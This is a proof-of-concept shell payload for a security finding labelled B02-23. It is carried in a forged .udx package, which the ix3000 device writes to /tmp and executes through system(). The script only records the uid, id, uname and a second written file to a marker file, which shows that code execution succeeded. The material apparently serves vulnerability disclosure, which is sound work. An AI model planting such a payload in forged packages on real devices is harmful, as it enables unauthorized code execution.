#!/bin/sh
# B02-23 PoC marker payload: carried as record "run_once.sh" inside an attacker-forged .udx package.
# The vendor ix3000 writes it to /tmp/run_once.sh and runs
#     system("chmod a+x /tmp/run_once.sh;sh /tmp/run_once.sh &")
{
  echo "B02-23 POC MARKER: forged .udx accepted, run_once.sh record is executing"
  echo "B02-23 POC MARKER: $(grep -m1 '^Uid' /proc/self/status 2>/dev/null) $(id 2>/dev/null)"
  echo "B02-23 POC MARKER: uname: $(uname -a)"
  echo "B02-23 POC MARKER: second record written by SS_NETMAIN_WriteFileToFlash: $(cat /tmp/b02_23_written_by_udx 2>/dev/null)"
} > /tmp/b02_23_poc_marker 2>&1
cat /tmp/b02_23_poc_marker
